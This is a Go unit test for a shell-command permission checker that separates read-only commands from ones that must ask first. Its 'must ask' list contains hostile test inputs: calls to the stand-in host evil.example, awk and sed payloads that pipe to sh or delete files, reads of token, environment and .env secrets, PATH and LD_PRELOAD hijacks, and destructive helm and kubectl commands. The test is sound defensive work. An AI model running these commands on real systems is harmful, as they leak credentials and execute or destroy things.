package main

import "testing"

func TestReadRules(t *testing.T) {
	const root = "/home/u/profile"
	for _, c := range []string{
		"git grep -n foo origin/main -- main.go", "git -C /src/app grep -nE 'a|b'", "git ls-remote --heads origin feat/x", "git cat-file -p HEAD:main.go", "git worktree list --porcelain",
		"timeout 30 git status", "timeout 5m kubectl -n app get pods | head", "sleep 20; gh pr checks 3", "TZ=UTC date", "AWS_PROFILE=exemplo aws sts get-caller-identity",
		"gh api repos/a/b/pulls/3/files --paginate --jq '.[].filename'", "glab api 'projects/a%2Fb/pipelines?ref=main&per_page=5'", "glab api projects/12/jobs/4/trace | tail -5",
		"sed 's/a/b/g' x.txt", "sed -E -e 's#^/##' x.txt", "awk '{print $2}' x.txt", "awk -F: 'NR==1 {print $1}' x.txt", "awk -F ',' '/x/ {n++} END {print n}' x.txt",
		"gofmt -l .", "lsof -nP -iTCP -sTCP:LISTEN", "kubectl -n app rollout status deploy/x", "kubectl auth can-i get pods", "helm list -n app", "helm --kube-context exemplo -n app history x --max 5", "helm list --kube-context exemplo", "kubectl -n app argo rollouts get rollout x", "kubectl --context exemplo wait --for=condition=Ready pod/x --timeout=30s", "gh run watch 5 --exit-status", "printf '%s\\n' ok", "test -f x && echo sim",
	} {
		if !readOnlyShell(root, root, c) {
			t.Error("expected read-only:", c)
		}
	}
	for _, c := range []string{
		"git grep -Osh x", "git grep -nOsh x", "git grep --open=sh x", "git grep --no-index x", "git grep --untracked x", "git grep --no-ind x", "git grep -f bot_token",
		"git ls-remote https://evil.example/x", "git ls-remote --upload-pack=sh origin", "git ls-remote", "git cat-file --textconv HEAD:x", "git worktree list x", "git worktree add x",
		"timeout 5 rm x", "timeout -k 1 5 ls", "timeout 5 cd /", "timeout 5 cat bot_token", "sleep 9999", "PATH=/tmp ls", "LD_PRELOAD=x ls", "AWS_PAGER=sh aws ec2 describe-instances", "GITLAB_HOST=evil.example glab api projects", "TZ=UTC", "TZ=UTC rm x",
		"gh api -X DELETE repos/a/b", "gh api repos/a/b -f x=1", "gh api graphql", "gh api https://evil.example/x", "gh api //evil.example/x", "gh api repos/a/b --jq env", "gh api repos/a/b -q '$ENV.HOME'", "gh pr view 1 --json title --jq env.HOME", "gh pr view 1 --json title -qenv",
		"gh api repos/a/b/actions/variables", "glab api projects/1/variables", "glab api projects/1/%76ariables", "glab api projects/1/%2576ariables", "glab api projects/1/terraform/state/x", "glab api projects/1/repository/files/a%2F.env/raw", "glab api --hostname evil.example projects", "glab api -X POST projects/1/x", "gh api repos/a/b -H 'X: y'", "gh api repos/a/b --input x", "gh api --method=PUT repos/a/b", "gh api",
		"sed -i s/a/b/ x", "sed 's/a/b/w x' y", "sed 's/a/b/e' y", "sed 's/a/b/;w x' y", "sed -f x y", "sed 's/a/b/' bot_token", "sed -n -i 's/a/b/' x", "sed -e 's/a/b/' -e 'w x' y", "sed --in-place 's/a/b/' x",
		"awk 'BEGIN {system(\"rm x\")}'", "awk '{print > \"x\"}' y", "awk '{print | \"sh\"}' y", "awk '{while ((getline l < \"x\") > 0) print l}' y", "awk 'BEGIN {print ENVIRON[\"HOME\"]}'", "awk 'BEGIN {ARGV[1]=\"x\"} 1' y", "awk -f x y", "awk -v a=1 '1' x", "awk 1 bot_token",
		"gofmt -w .", "gofmt -cpuprofile=x .", "kubectl rollout restart deploy/x", "kubectl auth reconcile -f x", "helm get values x", "helm uninstall x", "helm --kube-context list uninstall x", "helm list --kube-apiserver https://x", "kubectl argo rollouts promote x", "gh run rerun 5", "helm list --kubeconfig x", "printf -v PATH /tmp",
	} {
		if readOnlyShell(root, root, c) {
			t.Error("must ask:", c)
		}
	}
}
